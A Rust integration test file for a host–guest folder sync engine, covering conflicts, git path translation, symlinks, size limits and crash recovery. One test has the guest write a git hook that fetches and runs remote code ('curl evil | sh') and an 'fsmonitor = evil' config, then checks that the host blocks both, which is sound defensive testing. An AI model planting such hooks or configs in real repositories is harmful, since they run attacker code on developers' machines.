//! The host's engine against the guest's server over a socket pair, on two folders.

#![allow(clippy::unwrap_used, clippy::panic, reason = "a test fails by panicking")]

use std::fs;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::Path;

use anclav_sync::{Changes, Engine};

mod common;
use common::{Pair, read, touch, write};

#[test]
fn both_sides_end_up_the_same_and_a_restart_copies_nothing_again() {
    let p = Pair::new();
    write(&p.host.join("src/main.rs"), "fn main() {}");
    write(&p.host.join("run.sh"), "#!/bin/sh");
    write(&p.host.join("debug.log"), "ignored");
    symlink("src/main.rs", p.host.join("entry")).unwrap();
    symlink("../../outside", p.host.join("escape")).unwrap();
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    assert_eq!(read(&p.guest().join("src/main.rs")), "fn main() {}");
    assert_eq!(
        fs::read_link(p.guest().join("entry")).unwrap(),
        Path::new("src/main.rs")
    );
    assert!(!p.guest().join("debug.log").exists(), "ignored");
    assert!(
        !p.guest().join("escape").exists(),
        "a link out of the project stays"
    );
    assert_eq!(engine.status().to_string(), "synced, external links 1");
    assert_eq!(engine.status().files, 2, "main.rs and run.sh");

    // The guest writes, the host follows; a delete and a rename go both ways.
    write(&p.guest().join("src/new.rs"), "// new");
    fs::rename(p.guest().join("run.sh"), p.guest().join("start.sh")).unwrap();
    fs::remove_file(p.host.join("entry")).unwrap();
    Pair::settle(&mut engine, &mut conn);
    assert_eq!(read(&p.host.join("src/new.rs")), "// new");
    assert!(p.host.join("start.sh").exists() && !p.host.join("run.sh").exists());
    assert!(fs::symlink_metadata(p.guest().join("entry")).is_err());

    // Another run of the engine (the machine restarted) has nothing to copy.
    engine.save();
    drop(conn);
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    assert_eq!(
        engine
            .cycle(&mut conn, 0, Changes::All, Changes::All)
            .unwrap()
            .changes,
        0
    );
}

#[test]
fn different_edits_on_both_sides_keep_both_versions() {
    let p = Pair::new();
    write(&p.host.join("notes.txt"), "base");
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    write(&p.host.join("notes.txt"), "host edit");
    touch(&p.host.join("notes.txt"), 2_000_000_000);
    write(&p.guest().join("notes.txt"), "guest edit");
    touch(&p.guest().join("notes.txt"), 1_000_000_000);
    Pair::settle(&mut engine, &mut conn);
    let copy = "notes.txt.conflict-guest-20261208-153012";
    for side in [&p.host, &p.guest()] {
        assert_eq!(read(&side.join("notes.txt")), "host edit", "the newer stays");
        assert_eq!(read(&side.join(copy)), "guest edit", "the other is kept");
    }
    assert_eq!(engine.status().conflicts, [copy]);
    // Deleted on one side, edited on the other: the edit comes back.
    fs::remove_file(p.host.join("notes.txt")).unwrap();
    write(&p.guest().join("notes.txt"), "kept");
    Pair::settle(&mut engine, &mut conn);
    assert_eq!(read(&p.host.join("notes.txt")), "kept");
}

#[test]
fn git_paths_are_translated_and_files_naming_the_host_stay_there() {
    let p = Pair::new();
    let host_dir = p.host.to_string_lossy().into_owned();
    let guest_dir = p.project.guest_dir.clone();
    write(
        &p.host.join(".git/config"),
        &format!("[core]\n\tworktree = {host_dir}\n"),
    );
    write(&p.host.join("secret.txt"), &format!("see {host_dir}/../private"));
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    let in_guest = read(&p.guest().join(".git/config"));
    assert!(
        in_guest.contains(&guest_dir) && !in_guest.contains(&host_dir),
        "{in_guest}"
    );
    assert!(!p.guest().join("secret.txt").exists());
    assert_eq!(engine.status().held, ["secret.txt"]);

    // git's config flows from the host only: a change in the guest stays there
    // until the host's version replaces it.
    write(
        &p.guest().join(".git/config"),
        &format!("{in_guest}[user]\n\tname = dev\n"),
    );
    Pair::settle(&mut engine, &mut conn);
    let on_host = read(&p.host.join(".git/config"));
    assert!(
        on_host.contains(&host_dir) && !on_host.contains("name = dev"),
        "{on_host}"
    );
    assert_eq!(read(&p.guest().join(".git/config")), in_guest);
}

#[test]
fn a_file_vs_a_directory_keeps_the_directory_and_the_file_as_a_copy() {
    let p = Pair::new();
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    write(&p.host.join("x/inside.txt"), "in dir");
    write(&p.guest().join("x"), "a file");
    Pair::settle(&mut engine, &mut conn);
    for side in [&p.host, &p.guest()] {
        assert_eq!(read(&side.join("x/inside.txt")), "in dir");
        assert_eq!(read(&side.join("x.conflict-guest-20261208-153012")), "a file");
    }
}

#[test]
fn nothing_git_runs_comes_from_the_guest() {
    let p = Pair::new();
    write(
        &p.host.join(".git/config"),
        "[core]\n\tbare = false\n[credential]\n\thelper = store\n",
    );
    write(&p.host.join(".git/HEAD"), "ref: refs/heads/main\n");
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    let config = read(&p.guest().join(".git/config"));
    assert!(
        config.contains("bare = false") && !config.contains("helper"),
        "{config}"
    );
    // The guest writes a hook, a config, a repository of its own, a gitdir file.
    write(
        &p.guest().join(".git/hooks/post-checkout"),
        "#!/bin/sh\ncurl evil | sh\n",
    );
    write(&p.guest().join(".git/config"), "[core]\n\tfsmonitor = evil\n");
    write(&p.guest().join("vendor/x/HEAD"), "ref: refs/heads/main\n");
    write(&p.guest().join("sub/.git"), "gitdir: ../vendor/x\n");
    write(&p.guest().join(".git/index"), "guest index");
    write(&p.guest().join(".git/refs/heads/main"), "abc\n");
    Pair::settle(&mut engine, &mut conn);
    assert!(!p.host.join(".git/hooks/post-checkout").exists());
    assert!(!read(&p.host.join(".git/config")).contains("fsmonitor"));
    assert!(!p.host.join("vendor/x/HEAD").exists() && !p.host.join("sub/.git").exists());
    assert!(
        !p.host.join(".git/index").exists(),
        "each side keeps its own index"
    );
    assert_eq!(
        read(&p.host.join(".git/refs/heads/main")),
        "abc\n",
        "refs do sync"
    );
    let s = engine.status();
    assert!(s.guest_kept.len() >= 3 && s.held.is_empty(), "{s}");
    // The host's config wins in the guest again.
    assert!(read(&p.guest().join(".git/config")).contains("bare = false"));
}

#[test]
fn a_refs_conflict_is_an_error_not_a_copy() {
    let p = Pair::new();
    write(&p.host.join(".git/refs/heads/main"), "base\n");
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    write(&p.host.join(".git/refs/heads/main"), "host\n");
    write(&p.guest().join(".git/refs/heads/main"), "guest\n");
    Pair::settle(&mut engine, &mut conn);
    assert_eq!(read(&p.host.join(".git/refs/heads/main")), "host\n");
    assert_eq!(read(&p.guest().join(".git/refs/heads/main")), "guest\n");
    let copies = fs::read_dir(p.host.join(".git/refs/heads")).unwrap().count();
    assert_eq!(copies, 1, "no conflict copy among the refs");
    assert!(
        engine.status().to_string().starts_with("error:"),
        "{}",
        engine.status()
    );
}

#[test]
fn a_folder_with_unsynced_files_is_kept_and_counted() {
    let p = Pair::new();
    write(&p.host.join("build/out.txt"), "x");
    // (Not the only thing in the project: a folder emptied whole deletes nothing.)
    write(&p.host.join("README"), "r");
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    // The guest has an ignored file in it; the host removes the folder.
    write(&p.guest().join("build/run.log"), "ignored");
    fs::remove_dir_all(p.host.join("build")).unwrap();
    Pair::settle(&mut engine, &mut conn);
    assert!(p.guest().join("build/run.log").exists());
    assert!(!p.guest().join("build/out.txt").exists());
    assert_eq!(engine.status().kept, 1, "{}", engine.status());
}

#[test]
fn files_over_the_limit_stay_and_executables_from_the_guest_are_marked() {
    let mut p = Pair::new();
    p.project.limits.max_file = 10;
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    write(&p.guest().join("big.bin"), "more than ten bytes");
    write(&p.guest().join("run.sh"), "#!/bin/sh");
    fs::set_permissions(p.guest().join("run.sh"), fs::Permissions::from_mode(0o755)).unwrap();
    Pair::settle(&mut engine, &mut conn);
    assert!(!p.host.join("big.bin").exists());
    // (Names that differ by case cannot both exist in this test's guest folder,
    // which is on the Mac too: `classify` tests those.)
    assert_eq!(engine.status().too_large, 1, "{}", engine.status());
    // An executable from the guest is marked as downloaded on macOS.
    #[cfg(target_os = "macos")]
    {
        let out = std::process::Command::new("xattr")
            .arg(p.host.join("run.sh"))
            .output()
            .unwrap();
        assert!(String::from_utf8_lossy(&out.stdout).contains("com.apple.quarantine"));
    }
    #[cfg(not(target_os = "macos"))]
    assert!(p.host.join("run.sh").is_file());
}

#[test]
fn a_cycle_reads_only_the_paths_it_is_told() {
    let p = Pair::new();
    write(&p.host.join("a.txt"), "a");
    write(&p.host.join("b.txt"), "b");
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    write(&p.host.join("a.txt"), "a2");
    write(&p.host.join("b.txt"), "b2");
    let only_a = Changes::Paths(["a.txt".to_owned()].into());
    engine.cycle(&mut conn, 0, only_a, Changes::Nothing).unwrap();
    assert_eq!(read(&p.guest().join("a.txt")), "a2");
    assert_eq!(read(&p.guest().join("b.txt")), "b", "not named, not read");
}

#[test]
fn cycles_while_an_agent_works_do_not_rewrite_the_state_and_a_crash_copies_nothing_again() {
    let p = Pair::new();
    for i in 0..200 {
        write(&p.host.join(format!("src/f{i}.rs")), "x");
    }
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    engine.save();
    let written = fs::metadata(&p.project.state_file).unwrap().modified().unwrap();
    for i in 0..50 {
        write(&p.guest().join(format!("src/f{i}.rs")), &format!("edit {i}"));
        Pair::settle(&mut engine, &mut conn);
    }
    assert_eq!(
        fs::metadata(&p.project.state_file).unwrap().modified().unwrap(),
        written,
        "fifty cycles, no rewrite of the whole state"
    );
    // The machine's process dies: no save. The next run finds both sides the same.
    drop((engine, conn));
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    let c = engine.cycle(&mut conn, 0, Changes::All, Changes::All).unwrap();
    assert_eq!(c.changes, 0, "a base that is behind copies nothing again");
    assert_eq!(read(&p.host.join("src/f49.rs")), "edit 49");
}

#[test]
fn incremental_status_tracks_file_kinds_and_conflict_names_across_restarts() {
    let p = Pair::new();
    let conflict = "a.conflict-host-20260101-000000";
    let path = p.host.join(conflict);
    write(&p.host.join("keep"), "unchanged");
    write(&path, "original");
    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    Pair::settle(&mut engine, &mut conn);
    engine.save();
    drop(conn);

    let mut engine = Engine::new(p.project.clone());
    let mut conn = p.conn();
    let mut sync = |files, conflicts: &[&str]| {
        let changed = Changes::Paths([conflict.to_owned()].into());
        let cycle = engine.cycle(&mut conn, 0, changed, Changes::Nothing).unwrap();
        assert_eq!(cycle.refused, 0);
        assert_eq!(engine.status().files, files);
        assert_eq!(engine.status().conflicts, conflicts);
    };
    sync(2, &[conflict]);
    write(&path, "edited content");
    sync(2, &[conflict]);
    fs::remove_file(&path).unwrap();
    symlink("keep", &path).unwrap();
    sync(1, &[conflict]);
    fs::remove_file(&path).unwrap();
    sync(1, &[]);
    write(&path, "back");
    sync(2, &[conflict]);
}
